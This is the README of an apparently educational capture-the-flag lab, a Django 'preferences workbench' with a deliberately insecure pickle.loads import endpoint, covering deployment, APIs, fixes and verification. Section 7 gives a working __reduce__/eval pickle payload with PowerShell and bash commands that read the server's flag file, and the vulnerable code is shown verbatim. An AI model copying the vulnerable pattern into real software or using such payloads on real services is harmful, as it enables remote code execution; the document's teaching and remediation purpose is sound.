# 不安全反序列化（Python · Django · pickle · Gunicorn）

> CNS-A 题强化版 · 组员1 靶场场景 #6 · `deserialize-python-django`
>
> **教学靶场声明**：本场景的应用**故意存在不安全反序列化漏洞**——导入接口对用户提交的 Base64 数据直接调用 `pickle.loads`。恶意 pickle 可在服务端执行任意代码。仅用于本地隔离环境中的网络安全教学与演练，**禁止部署到公网或任何生产环境**。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `deserialize-python-django` |
| 漏洞类别 | 不安全反序列化（Insecure Deserialization），OWASP **A08:2025 – Software or Data Integrity Failures**，CWE-502 |
| 技术栈 | Python **3.12.16** · Django **5.2.20 LTS** · Gunicorn **27.0.1** |
| 难度 | ★★★★（hard） |
| 应用端口 | 容器内 `8000`（Gunicorn 直接监听 `0.0.0.0:8000`，无其他服务） |
| 容器形态 | **单容器**，统一入口 `docker-compose.yml` |
| 内存 / CPU 限制 | `512m` / `1.0`，`pids_limit: 256`，非 root（uid/gid `10001`） |
| flag 位置 | 容器内 `/app/flag`（entrypoint 从环境变量 `FLAG` 写入；权限 `400`，属主 `10001:10001`） |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `POST /api/preferences/import` 对用户提交的 Base64 解码后直接 `pickle.loads`，未校验签名、类型或格式 |
| 修复对照 | 改用 JSON 等数据格式并做 schema 校验；如需完整性再加服务端 HMAC 签名；绝不反序列化不可信的 pickle |

### 界面风格

首页是浅色、简洁的「栖木工作台 · 偏好设置」业务页面：白色卡片、蓝色主按钮、顶部品牌栏、左侧个人工作区信息卡。用户可设置显示名称、界面主题（明亮 / 暖白 / 薄荷）、内容语言、界面密度、是否显示侧边导航与启动页，并可在「配置迁移」区域生成导出串、复制导出串、粘贴导入串并恢复配置。

页面**不显示**题面、分值、Hint、Flag 提交表单、`/verify`、`pickle`、`反序列化`、`不安全` 等字样，保持普通业务页面。题面、精简后的 hint 和「提交 Flag」由 `fd` 平台承载；平台提交时转发到实例 `POST /verify`。

页面 CSS/JS 全部内联在 Django 模板中，不使用外部字体、CDN 或任何静态文件，因此应用没有可被 Web 直接访问的静态目录；`/app/flag` 不在模板目录或任何 Web 可服务路径下。

![栖木工作台偏好设置首页](docs/evidence/01-workbench-preferences.png)

---

## 二、交付物清单（对照《调度需求文档》）

目录按最新《调度需求文档》的约定命名为 `challenges/deserialize-python-django/`，与 `meta.json` 的 `id` 一致。

```
challenges/deserialize-python-django/
├── docker-compose.yml              # 统一调度入口（服务名 app，FLAG 注入，512m 限制）
├── Dockerfile                      # python:3.12-slim-bookworm + Django/Gunicorn + 非 root 用户
├── .dockerignore                   # 构建上下文排除项（docs/scripts/缓存等）
├── .gitignore                      # 本地缓存忽略项
├── meta.json                       # 场景元数据契约（保留原内容未改动）
├── flag.txt                        # 开发默认 flag（生产由调度器通过 FLAG 覆盖）
├── docker/
│   └── entrypoint.sh               # 写入 /app/flag → 清理开发回退文件与 FLAG 环境变量 → 启动 Gunicorn
├── src/                            # Django 工程（无数据库、无会话、无静态目录）
│   ├── manage.py
│   ├── requirements.txt            # 全部运行依赖锁定版本
│   └── workbench/
│       ├── __init__.py
│       ├── preferences.py          # 偏好默认值/选项；导出 pickle；导入 pickle.loads（漏洞点）
│       ├── settings.py             # Django 配置（DEBUG=False，无数据库，基础安全响应头）
│       ├── urls.py                 # 路由
│       ├── views.py                # 首页、体检、偏好 API、导入/导出、/verify
│       ├── wsgi.py
│       └── templates/workbench/
│           └── index.html          # 浅色业务页面（内联 CSS/JS，生成/导入导出串）
├── scripts/
│   └── smoke_test.py               # 端到端冒烟测试（仅 Python 标准库，23 项断言）
├── docs/evidence/
│   ├── smoke-test-output.txt       # 实际运行输出（23/23 通过）
│   └── verification-report.md      # 验证报告（环境、结果、利用链、遗留问题）
└── README.md                       # 本文档
```

`meta.json` 保留原内容，关键字段如下（完整内容见文件）：

```json
{
  "id": "deserialize-python-django",
  "name": "反序列化（Python/Django）",
  "category": "反序列化",
  "owasp": "A08:2025",
  "techStack": {"language": "Python", "framework": "Django", "server": "Gunicorn"},
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8000,
  "memoryLimit": "512m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "hard",
  "hint": "服务端接收了一段经过编码的对象数据，尝试构造能被还原成预期类型的数据。",
  "timeoutMinutes": 30
}
```

---

## 三、架构与启动流程

```
┌──────────────────────── 单个 Docker 容器（非 root uid/gid 10001，mem 512m，cpus 1.0）────────────────────────┐
│                                                                                                            │
│  0.0.0.0:8000  ← 唯一对外端口（Gunicorn 27.0.1，1 个 sync worker）                                            │
│  ┌──────────────────────────────────────────────────────────────────────────────────────────────────────┐   │
│  │ Django 5.2.20 LTS                                                                                   │   │
│  │   GET  /                          栖木工作台 · 偏好设置（内联 CSS/JS，无静态目录）                     │   │
│  │   GET  /healthz                   存活探针：{"status":"UP","app":"UP"}                               │   │
│  │   GET  /api/preferences           默认偏好 + 可选项                                                   │   │
│  │   POST /api/preferences/export    dict → pickle.dumps → Base64（正常导出）                            │   │
│  │   POST /api/preferences/import    Base64 → pickle.loads（故意漏洞，结果直接返回）                     │   │
│  │   POST /verify                    读取 /app/flag，hmac.compare_digest，返回 passed 布尔值              │   │
│  └──────────────────────────────────────────────────────────────────────────────────────────────────────┘   │
│                       ▲                                                                                    │
│                       └── entrypoint.sh：FLAG → 临时文件 → 原子替换 /app/flag（400） → 清除 FLAG 环境变量     │
└────────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 3.1 容器启动顺序（`docker/entrypoint.sh`）

1. 读取环境变量 `FLAG`。若为空，则依次尝试已有的 `/app/flag`（同一容器重启场景）和镜像内 `/app/flag.txt`（开发回退）。flag 值从不出现在日志中。
2. 去掉 `FLAG` 值首尾的 CR/LF；若最终为空则退出并报错。
3. 以 `umask 077` 写入临时文件 `/app/.flag.<pid>`，`chmod 400` 后通过 `mv -f` 原子替换为 `/app/flag`。**不能直接覆盖旧的只读 flag 文件**：属主虽然是 10001，但 `400` 没有写位，直接 `>` 重定向在 `docker compose restart` 时会 `Permission denied`；重命名只依赖 `/app` 目录的写权限（该目录属主为 10001）。
4. 删除开发回退文件 `/app/flag.txt`，并 `unset FLAG`，然后 `exec gunicorn ...` 启动应用。应用进程环境里不再保留原始 `FLAG`，flag 只从 `/app/flag` 读取。
5. Gunicorn 以单 worker 运行：`workbench.wsgi:application --bind 0.0.0.0:8000 --workers 1 --timeout 30 --graceful-timeout 20`，访问日志只记录请求行，不记录请求体。

本场景没有数据库、迁移、登录、会话或静态目录：`DATABASES = {}`，偏好只保存在浏览器（localStorage），服务端在导入/导出时仅作为序列化转换器。这样可以聚焦“不可信数据进入 pickle”这一处漏洞。

### 3.2 CSRF 与无状态设计

- JSON API（`/api/preferences/export`、`/api/preferences/import`）与 `/verify` 在代码中标注 `@csrf_exempt`：它们不依赖 Cookie/会话、无状态，便于平台和标准库测试脚本直接调用。
- `CsrfViewMiddleware` 仍然保留在 `MIDDLEWARE` 中；应用没有 HTML 表单 POST 端点。**CSRF 不是本场景的漏洞点**，导入接口的问题是对不可信数据使用 pickle。
- 首页的导出、复制、导入全部通过 `fetch` 调用上述 JSON API，不需要 CSRF token，页面在调度器反代（任意主机名）下也能正常调用。

---

## 四、快速开始

在场景目录 `challenges/deserialize-python-django/` 下执行（Windows PowerShell；Windows PowerShell 中请用 `curl.exe` 而非别名 `curl`）：

```powershell
# 构建并启动（默认宿主端口 8000）
docker compose up -d --build

# 查看状态与日志
docker compose ps
docker compose logs -f app

# 浏览器访问
# http://127.0.0.1:8000

# 健康检查
curl.exe -sS http://127.0.0.1:8000/healthz
# {"status": "UP", "app": "UP"}

# 停止并销毁实例
docker compose down
```

Bash（Git Bash / WSL / Linux）等价命令：`docker compose up -d --build`、`docker compose ps`、`docker compose down`。

### 4.1 使用 18006 端口与本场景验证项目名

```powershell
$env:HOST_PORT = '18006'
docker compose -p cns-deserialize up -d --build

# 浏览器访问 http://127.0.0.1:18006
docker compose -p cns-deserialize ps
docker compose -p cns-deserialize logs --no-color --tail 20

# 运行冒烟测试（仅标准库）
python scripts\smoke_test.py --base-url http://127.0.0.1:18006 --expected-flag "flag{dev_deserialize_python_django_2026}"

# 清理测试实例
docker compose -p cns-deserialize down
Remove-Item Env:HOST_PORT
```

本次交付实际使用的项目名为 `cns-deserialize`，容器名为 `cns-deserialize-app-1`，镜像为 `cns-range/deserialize-python-django:latest`。

### 4.2 注入自定义 flag（调度器等价操作）

```powershell
$env:FLAG = 'flag{my-unique-workbench-flag}'
$env:HOST_PORT = '18081'
docker compose -p my-workbench up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
FLAG='flag{my-unique-workbench-flag}' HOST_PORT=18081 docker compose -p my-workbench up -d --build
```

每个实例应使用不同的 `FLAG`。已使用独立项目 `cns-deserialize-flagcheck`、端口 `18016`、`FLAG=flag{custom_deserialize_instance_b_7e4c1a}` 实测：实例 B 的恶意 pickle 读到自定义值并通过 `/verify`；B 拒绝开发默认值，主实例 A 拒绝 B 的自定义值（详见验证报告）。

> 说明：未设置 `FLAG` 时，compose 默认值为 `flag{dev_deserialize_python_django_2026}`（与 `flag.txt` 一致）；即使不传 `FLAG`，entrypoint 也会回退到镜像内 `flag.txt` 或上一次写入的 `/app/flag`。生产调度必须显式注入唯一值，不能依赖默认值。

### 4.3 给组员2 调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`；镜像 `cns-range/deserialize-python-django:latest`（约 252MB） |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，调度器不同 `-p` 项目名即可并发启动同一场景多个实例 |
| flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType = env`）；entrypoint 写入 `/app/flag` 后从进程环境移除 |
| 端口 | 容器内 `8000`；`HOST_PORT` 可覆盖宿主端口（默认 8000，`HOST_PORT=0` 可让 Docker 随机分配），最终以 `meta.appPort` 为准 |
| 通关校验 | 调度器将用户提交值 POST 到 `http://<实例>:8000/verify`，`Content-Type: application/json`，请求体 `{"flag":"用户提交值"}`，根据响应 `passed` 布尔值记录通关 |
| 健康检查 | `GET /healthz` 返回 200 `{"status":"UP","app":"UP"}`；compose 已内置 HEALTHCHECK（容器内 Python urllib 探测） |
| 资源限制 | compose 已设置 `mem_limit: 512m`、`cpus: 1.0`、`pids_limit: 256`、`user: "10001:10001"`、`security_opt: no-new-privileges:true`、`restart: "no"`；调度器可按 `meta.memoryLimit` 覆盖 |
| 数据生命周期 | 无数据库/无卷；容器重建即恢复默认状态。偏好仅保存在用户浏览器；平台通关记录由平台侧保存 |
| 重启 | 同一容器 `docker compose restart` 会重新执行 entrypoint，复用当前 `FLAG` 环境值原子重写 `/app/flag`，已实测重启后健康且冒烟 23/23 通过 |
| 安全边界 | 应用存在**真实 RCE**；必须每用户独立实例、内网隔离、不对外暴露。勿在挂载敏感宿主目录或共享网络中运行 |

---

## 五、接口契约

所有 API 返回 JSON；除 `/` 外均不带尾斜杠。JSON API 的 Content-Type 为 `application/json`，内容以 UTF-8 编码（中文不被转义为 `\uXXXX`）。

| 方法 | 路径 | 请求 | 成功响应 / 说明 |
|---|---|---|---|
| GET | `/` | — | `200 text/html`，中文「栖木工作台 · 偏好设置」业务页面 |
| GET | `/healthz` | — | `200 {"status":"UP","app":"UP"}`，不读取 flag 文件，不泄露内部路径 |
| GET | `/api/preferences` | — | `200 {"preferences": {默认偏好}, "options": {可选项}}` |
| POST | `/api/preferences/export` | `{"preferences": {…}}`；空 body 或 `{}` 使用默认偏好 | `200 {"ok":true,"export":"<Base64>","preferences":{规范化后的偏好}}`；非法配置 → `400 {"ok":false,"error":"…"}` |
| POST | `/api/preferences/import` | `{"export":"<Base64>"}` | `200 {"ok":true,"resultType":"<类型名>","result":<任意可 JSON 化结果>,"applied":<bool>}`；缺失/非法 Base64/非法 pickle → `400 {"ok":false,"error":"…"}` |
| POST | `/verify` | `{"flag":"<候选值>"}` | `200 {"passed":true|false}`；缺失、非字符串、空字符串、错误值均 `false`；flag 文件不可用时 `503` |

### 5.1 默认偏好与可选项

```json
{
  "preferences": {
    "display_name": "林晓",
    "theme": "light",
    "language": "zh-CN",
    "density": "comfortable",
    "sidebar": true,
    "start_page": "overview"
  },
  "options": {
    "themes": [
      {"value": "light", "label": "明亮"},
      {"value": "warm", "label": "暖白"},
      {"value": "mint", "label": "薄荷"}
    ],
    "languages": [
      {"value": "zh-CN", "label": "简体中文"},
      {"value": "en", "label": "English"}
    ],
    "densities": [
      {"value": "comfortable", "label": "舒适"},
      {"value": "compact", "label": "紧凑"}
    ],
    "start_pages": [
      {"value": "overview", "label": "概览"},
      {"value": "tasks", "label": "待办"},
      {"value": "notes", "label": "便签"}
    ]
  }
}
```

### 5.2 导出

- 请求体没有 `preferences` 字段（包括空 body、`{}`）时使用默认偏好；`preferences` 中省略的字段用默认值补齐。
- 写入的导出串是 `Base64(pickle.dumps(preferences_dict, protocol=pickle.HIGHEST_PROTOCOL))`；Python 3.12 下协议为 5，默认导出 Base64 以 `gAWV...` 开头。
- 导出侧做业务校验：`display_name` 必须是 1–40 个字符的文本（会去除首尾空白）；`theme`/`language`/`density`/`start_page` 必须在可选项内；`sidebar` 必须是布尔值；出现未知配置项会返回 400。此校验**只用于导出生成**，导入侧不会在 `pickle.loads` 之前做同样校验。

```powershell
$base = 'http://127.0.0.1:18006'
$body = @{
  preferences = @{
    display_name = '周宁'; theme = 'mint'; language = 'en'
    density = 'compact'; sidebar = $false; start_page = 'tasks'
  }
} | ConvertTo-Json -Depth 5 -Compress
$exported = Invoke-RestMethod -Method Post -Uri "$base/api/preferences/export" -ContentType 'application/json' -Body $body
$exported.ok
$exported.export
```

正常导入：

```powershell
$importBody = @{ export = $exported.export } | ConvertTo-Json -Compress
$restored = Invoke-RestMethod -Method Post -Uri "$base/api/preferences/import" -ContentType 'application/json' -Body $importBody
$restored.resultType   # dict
$restored.applied      # True
$restored.result       # 与 $exported.preferences 相同
```

### 5.3 导入结果与 JSON 序列化

`pickle.loads` 的返回值会经过 `_json_safe()` 转换后放入 `result`：

- `dict` / `list` / `tuple` / `set` / `str` / 数字 / 布尔 / `null` 原样或递归转换；**字符串会原样保留**，因此恶意 pickle 返回的 flag 字符串会直接出现在 `result` 中。
- `bytes` 转为 `{"type":"bytes","base64":"..."}`；其他自定义对象转为截断后的 `repr` 文本。
- `resultType` 为 Python 类型名（如 `dict`、`str`）；`applied` 仅表示结果是否为 `dict`（页面还会校验字段是否合法后再自动应用）。
- 即使结果不是 `dict`，接口仍返回 `200` 和完整的 `result`，以便页面「还原结果」区域展示；这是题目要求的行为。

```json
{
  "ok": true,
  "resultType": "str",
  "result": "flag{...}\n",
  "applied": false
}
```

### 5.4 `/verify`

```powershell
$body = @{ flag = 'flag{dev_deserialize_python_django_2026}' } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $body
# passed
# ------
# True
```

```bash
curl -s -X POST http://127.0.0.1:8000/verify -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_deserialize_python_django_2026}"}'
# {"passed": true}
```

实现位于 `src/workbench/views.py`：每次请求读取 `/app/flag`，两端 `strip()` 后用 `hmac.compare_digest` 比较 UTF-8 字节；缺失/空值/非字符串直接 `False`，不返回期望值或异常细节。`/verify` 不是 flag 读取接口——它只返回布尔结果。

---

## 六、漏洞说明

### 6.1 业务数据流

「个人工作台偏好配置迁移」允许用户：

1. 调整显示名称、主题、语言、界面密度、侧边导航和启动页；
2. 点击「生成导出串」，由后端把偏好 `dict` 用 `pickle.dumps` 后 Base64 编码，作为可复制的一段字符串；
3. 把导出串粘贴到另一台设备的「导入已有配置」，由后端 Base64 解码后直接 `pickle.loads` 还原成对象；若结果为映射则恢复表单，否则把还原结果原样展示。

业务本身并不需要 pickle：偏好是纯数据。选择 pickle 是**故意的错误实现**，为了构造“对不可信数据反序列化”这一真实漏洞。

### 6.2 漏洞代码

`src/workbench/preferences.py`：

```python
def export_preferences(candidate: Any) -> tuple[dict[str, Any], str]:
    normalized = normalize_export_preferences(candidate)
    blob = pickle.dumps(normalized, protocol=pickle.HIGHEST_PROTOCOL)
    encoded = base64.b64encode(blob).decode("ascii")
    return normalized, encoded


def _decode_base64(text: Any) -> bytes:
    compact = "".join(text.split())
    try:
        return base64.b64decode(compact, validate=True)
    except (binascii.Error, ValueError) as exc:
        raise ValueError("export is not valid base64") from exc


def import_preferences(encoded: Any) -> Any:
    raw = _decode_base64(encoded)     # 只检查 Base64 编码是否合法
    return pickle.loads(raw)          # 故意保留：对用户控制的字节直接反序列化
```

`src/workbench/views.py` 的 `import_view()` 接收 `{"export": "..."}`，调用 `import_preferences()` 后直接把返回对象交给 `_json_safe()` 并作为 `result` 返回。导入路径**没有**：

- 内容签名 / HMAC 校验；
- 反序列化类白名单或 `find_class` 限制；
- 对结果必须为 `dict` 的检查；
- 偏好字段校验（`normalize_export_preferences` 只在导出时调用）。

### 6.3 为什么能读取 flag

Python 的 pickle 流可以由 `__reduce__` 指定在 `pickle.loads` 期间调用的任意可调用对象及其参数。恶意对象：

```python
class FlagReader:
    def __reduce__(self):
        return (eval, ("open('/app/flag', encoding='utf-8').read()",))
```

反序列化时，服务端会执行：

```python
eval("open('/app/flag', encoding='utf-8').read()")
```

`eval` 是 Python 内置函数，在 unpickler 的调用上下文可直接解析；表达式返回 flag 文件内容（字符串）。`pickle.loads` 的返回值就是该字符串，视图把它放入 JSON 的 `result` 字段返回给调用者。应用进程以 uid 10001 运行，`/app/flag` 属主是 10001、权限 `400`，因此该代码可以读取它。

同理，攻击者也可以执行其他 Python 代码（列目录、读环境变量、发起网络请求等），本场景的 `eval` 利用只是最短通关链。

**flag 的暴露面**：首页、`/healthz`、`/api/preferences`、正常导出串、正常导入结果与 `/verify` 的响应都不含期望 flag；`/app/flag` 不在 Web 可服务路径，`GET /flag` 与 `GET /app/flag` 均返回 404。必须先通过恶意 pickle 在服务端执行代码，才能拿到它。

### 6.4 其他实现选择（不是漏洞点）

- 导入/导出 JSON 接口 `@csrf_exempt`：它们无 Cookie 会话、无状态，便于测试与调度平台调用；CSRF 中间件仍启用，不要把它误认为本场景的漏洞。
- 导入异常统一返回 400 和中文通用提示，不回显异常堆栈或内部路径。
- `/verify` 使用恒定时间比较；flag 值在 entrypoint 写完文件后从进程环境 `unset`；开发回退文件 `/app/flag.txt` 在运行时删除；日志不打印 flag。
- 导出侧严格校验偏好字段，避免把明显错误的业务数据写入导出串；但这不构成导入侧的安全控制。

---

## 七、攻击步骤（API 链路已实测；浏览器共用同一接口）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18006`（或默认 `8000`），看到浅色「栖木工作台 · 偏好设置」页面，页面上没有题面、Hint、提交 Flag 表单或任何漏洞提示。
2. 可先在页面修改若干偏好，点击「生成导出串」，在「我的导出串」文本框里看到一段 Base64（默认偏好导出以 `gAWV...` 开头）。这证明导出数据来自服务端序列化。
3. 在本地用 Python 3 构造恶意 pickle 并打印 Base64：

   ```python
   import base64
   import pickle

   class FlagReader:
       def __reduce__(self):
           return (eval, ("open('/app/flag', encoding='utf-8').read()",))

   payload = base64.b64encode(pickle.dumps(FlagReader(), protocol=4)).decode("ascii")
   print(payload)
   ```

   `__reduce__` 返回 `(eval, ("open('/app/flag', encoding='utf-8').read()",))`，`pickle.loads` 时会执行读取 `/app/flag` 的表达式并返回字符串。协议 4 在 Python 3.12 服务端可正常反序列化（服务端默认导出用协议 5，也可以）。

4. 回到页面，把 Base64 粘贴进「导入已有配置」文本框，点击「导入并恢复」。
   - 接口会返回 `resultType: "str"`、`result: "flag{...}\n"`、`applied: false`；
   - 页面下方「还原结果」面板会直接显示还原出的 flag 字符串（类型标记为 `str`）；因为不是合法偏好映射，不会自动改表单。
5. 把读到的 flag 提交到 `fd` 平台的「提交 Flag」（平台转发到实例 `POST /verify`）；本地也可直接调用 `/verify`（见下）。返回 `{"passed": true}` 即通关。

> 本次交付通过真实 HTTP 请求验证了上述导出→恶意 pickle→导入→读 flag→`/verify` 全链路（见验证报告）；页面 JS 做了语法检查（Node `--check`），首页已由 Edge 无头浏览器实际渲染并留存截图（[`docs/evidence/01-workbench-preferences.png`](docs/evidence/01-workbench-preferences.png)）。页面会显示什么由同一套 API 的响应字段确定。

### 7.2 命令行 / 脚本复现（Windows PowerShell）

先生成 Base64（与 7.1 第 3 步相同的代码，输出复制到 `$payload`）：

```powershell
$base = 'http://127.0.0.1:18006'
$payload = '<粘贴上一步输出的 Base64>'
$body = @{ export = $payload } | ConvertTo-Json -Compress
$resp = Invoke-RestMethod -Method Post -Uri "$base/api/preferences/import" -ContentType 'application/json' -Body $body

$resp.ok
$resp.resultType       # str
$resp.applied          # False
$resp.result           # 服务端读到的 flag 字符串，末尾带换行
$flag = $resp.result.Trim()

$verifyBody = @{ flag = $flag } | ConvertTo-Json -Compress
Invoke-RestMethod -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $verifyBody
# passed : True
```

本次实际运行中，恶意导入请求与响应摘要为：

```text
POST /api/preferences/import  (Base64 长度 108)
HTTP 200
{"ok": true, "resultType": "str", "result": "flag{dev_deserialize_python_django_2026}\n", "applied": false}
POST /verify {"flag":"flag{dev_deserialize_python_django_2026}"}
HTTP 200 {"passed": true}
```

（上面为开发默认值，实际调度器注入的自定义 `FLAG` 会不同；实例 B 实测即返回了自定义值。）

Bash 用户可以直接用 `python3` 生成 `PAYLOAD` 后调用：

```bash
PAYLOAD="$(python3 - <<'PY'
import base64, pickle
class FlagReader:
    def __reduce__(self):
        return (eval, ("open('/app/flag', encoding='utf-8').read()",))
print(base64.b64encode(pickle.dumps(FlagReader(), protocol=4)).decode("ascii"))
PY
)"
curl -s -X POST http://127.0.0.1:18006/api/preferences/import \
  -H 'Content-Type: application/json' \
  -d "{\"export\":\"$PAYLOAD\"}"
```

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18006 --expected-flag "flag{dev_deserialize_python_django_2026}"
```

脚本仅使用 Python 标准库，覆盖健康检查、首页为纯业务页面且无题面/Flag 表单/敏感词、页面/健康/偏好接口不泄露 flag、`/flag` 与 `/app/flag` 返回 404、默认/自定义偏好导出与 pickle 解码确认、导出不含 flag、导出非法值 400、正常导入恢复、非法 Base64/非 pickle/缺失字段 400、`/verify` 错误/缺失/空值 false、**`__reduce__` + `eval` 恶意 pickle 经导入接口返回非 dict 字符串并读到运行时 flag**、`/verify` 接受该 flag、利用后服务与正常流程仍可用。共 **23 项断言，实测 23/23 通过**，退出码 0。输出存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。

脚本也支持不传 `--expected-flag`：此时会使用漏洞利用实际得到的 flag 进行 `/verify` 正例判断（仍会验证利用结果非空且为字符串）。

---

## 八、修复对照

| 漏洞根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 对用户提交的 Base64 直接 `pickle.loads` | **不反序列化不可信 pickle**：改用 JSON 等纯数据格式；偏好只需基本类型，用 JSON 即可 | 导入改为 `json.loads(base64.b64decode(...).decode("utf-8"))`，再用 `normalize_export_preferences()` 校验字段/值/类型 |
| 导出与导入格式相同且无完整性保护 | 需要防篡改时使用**服务端密钥 HMAC 签名**（或 JWT/MAC），先验签再解析；格式带版本号 | `v1.<base64(json)>.<hmac_sha256>`；导入时先验证版本与 HMAC，再解析 JSON |
| 反序列化结果类型无限定 | **白名单/模式校验**：只接受 `dict`，只允许已知键和允许的标量值 | 检查 `isinstance(data, dict)`，未知字段拒绝，字段类型/范围校验 |
| 以序列化类型名做 “白名单” 仍可能被绕过 | 不要自己实现 pickle 白名单（`find_class` 限制无法消除所有 gadget 风险）；不信任的 pickle 一律不加载 | 代码评审规则：`pickle.loads`、`pickle.load`、`yaml.load`（非 safe）、`marshal.loads` 不得接收外部数据 |
| RCE 后可直接读 flag | 纵深防御：应用以非 root 运行、flag 权限仅属主可读、进程环境不保留 `FLAG`、不挂载敏感宿主目录、限制容器能力/只读根文件系统（按需） | 本场景已做到非 root（10001）、`/app/flag` 权限 `400`、清除 `FLAG` 环境变量；不改变“pickle 不可信”的根因 |
| 校验逻辑与业务容器同权，拿到 RCE 即可读 flag | 把通关校验/flag 放到独立服务或平台侧，应用容器不持有 flag（更强隔离） | 生产教学调度可将 flag 校验移出应用容器，仅由调度器/独立 verify 服务持有 |

### 8.1 安全的导出/导入示例（文档对照，不应用到当前漏洞版）

```python
import base64
import binascii
import hashlib
import hmac
import json
import os

SIGNING_KEY = os.environ["PREFERENCES_SIGNING_KEY"].encode("utf-8")  # 服务端机密，不下发


def export_preferences_safe(candidate):
    normalized = normalize_export_preferences(candidate)
    body = json.dumps(normalized, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    token = base64.urlsafe_b64encode(body).decode("ascii")
    mac = hmac.new(SIGNING_KEY, token.encode("ascii"), hashlib.sha256).hexdigest()
    return normalized, f"v1.{token}.{mac}"


def import_preferences_safe(encoded):
    if not isinstance(encoded, str) or not encoded.startswith("v1."):
        raise PreferenceError("不支持的导出串版本")
    try:
        _version, token, mac = encoded.split(".")
        expected = hmac.new(SIGNING_KEY, token.encode("ascii"), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(expected, mac):
            raise PreferenceError("签名校验失败")
        data = json.loads(base64.urlsafe_b64decode(token.encode("ascii")).decode("utf-8"))
    except (ValueError, UnicodeDecodeError, binascii.Error) as exc:
        raise PreferenceError("导入串格式不正确") from exc
    if not isinstance(data, dict):
        raise PreferenceError("偏好配置必须是一个对象")
    return normalize_export_preferences(data)
```

修复后，恶意 pickle（例如 `eval` + 读 `/app/flag` 的 Base64 串）在 Base64 解码后只会被当作普通 JSON 文本解析并因签名/格式不符被拒绝，**不会触发任何反序列化执行**。正常偏好的导出/导入仍然工作，并且格式版本与签名能防止跨实例/篡改导入。

### 8.2 修复后的回归验证建议

- 提交 `__reduce__` 恶意 pickle 的 Base64：应返回 400 或“签名校验失败”，服务无任何命令执行、无 flag 泄露。
- 提交正常 JSON 导出串：导入后返回规范化 dict；非法字段、非法类型、超长显示名被拒绝。
- 直接请求 `/flag`、`/app/flag` 仍为 404；`/healthz`、页面与普通导出仍不含 flag。
- `/verify` 对正确/错误/缺失/空 flag 的行为保持不变；服务重启与自定义 `FLAG` 注入回归通过。
- 搜索代码确认不存在接收外部数据的 `pickle.load(s)` / 不安全 `yaml.load` / `marshal.loads` 调用；对 `pickle` 的导入仅可用于内部可信对象或完全移除依赖。

现有漏洞版冒烟测试脚本断言的是“漏洞可利用”；修复后应改为断言上述攻击被拦截。本次交付保留漏洞版用于教学，修复示例仅作文档对照，**没有**修改漏洞行为。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2（Docker Desktop，Linux 容器）· Docker Compose v5.8.1 · Windows PowerShell 5.1 · 宿主 Python 3.14.7（仅运行标准库测试脚本）· 容器内 Python 3.12.16 / Django 5.2.20 LTS / Gunicorn 27.0.1 · Node v24.21.0（仅用于页面内联 JS 语法检查）。完整记录见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| `docker compose -p cns-deserialize config` | ✅ 配置有效；默认不传 `HOST_PORT` 时为 `8000:8000`，`HOST_PORT=18006` 时为 `18006:8000`；`FLAG` 自定义值带 `{}` 也能正确传入 |
| 镜像构建 | ✅ 成功；`cns-range/deserialize-python-django:latest`，约 **252MB**；基于 `python:3.12-slim-bookworm`；依赖全部锁定版本安装 |
| 启动与健康检查 | ✅ 项目 `cns-deserialize`，容器 `cns-deserialize-app-1`，端口 `0.0.0.0:18006->8000/tcp`；约 4 秒内 `healthy`；`GET /healthz` → `200 {"status":"UP","app":"UP"}` |
| 运行用户 | ✅ Gunicorn master/worker 均为 uid/gid `10001(range)`；compose/Dockerfile 均设置非 root |
| 资源限制 | ✅ `mem_limit: 512m`（536,870,912 字节）、`cpus: 1.0`、`pids_limit: 256`、`no-new-privileges:true`、`restart: "no"` |
| 内存实测 | ✅ 最终容器重启、冒烟及自检请求后 cgroup `memory.peak` = **68,157,440 字节 ≈ 65.0 MiB**（limit 512 MiB）；`docker stats` 空闲约 48.8 MiB / 512 MiB（9.53%），pids=3；`memory.events` 中 `max=0 oom=0 oom_kill=0` |
| flag 存放与权限 | ✅ `/app/flag` 权限 `400`、属主 `10001:10001`；运行时 `/app/flag.txt` 已删除；PID 1 环境中无 `FLAG`；启动日志与访问日志均不含 flag 值（检查结果 `main_log_contains_dev_flag=False`） |
| 页面上无敏感内容 | ✅ 首页 HTML 不含 `反序列化/pickle/题目/题面/Hint/Flag/提交 Flag/verify/靶场/分值/CWE-502` 等字样，不含期望 flag；标题为「偏好设置 · 栖木工作台」 |
| flag 不可由 Web 直接访问 | ✅ `GET /flag` → 404，`GET /app/flag` → 404；`/healthz`、`/api/preferences`、正常导出均不含 flag |
| 正常导出 | ✅ 空请求体/自定义偏好均返回 Base64；测试进程 Base64 解码再 `pickle.loads` 得到与提交一致的 `dict`（默认 180 字节、自定义 164 字节的 Base64 串） |
| 正常导入与异常输入 | ✅ 正常导出串导入返回 `resultType=dict`、`applied=True` 并还原偏好；非法 Base64/非 pickle/缺失 export/非法 theme 均返回 400 和通用中文错误 |
| `/verify` 正反例 | ✅ 错误/缺失/空 flag → `200 {"passed":false}`；通过漏洞得到的 flag → `200 {"passed":true}` |
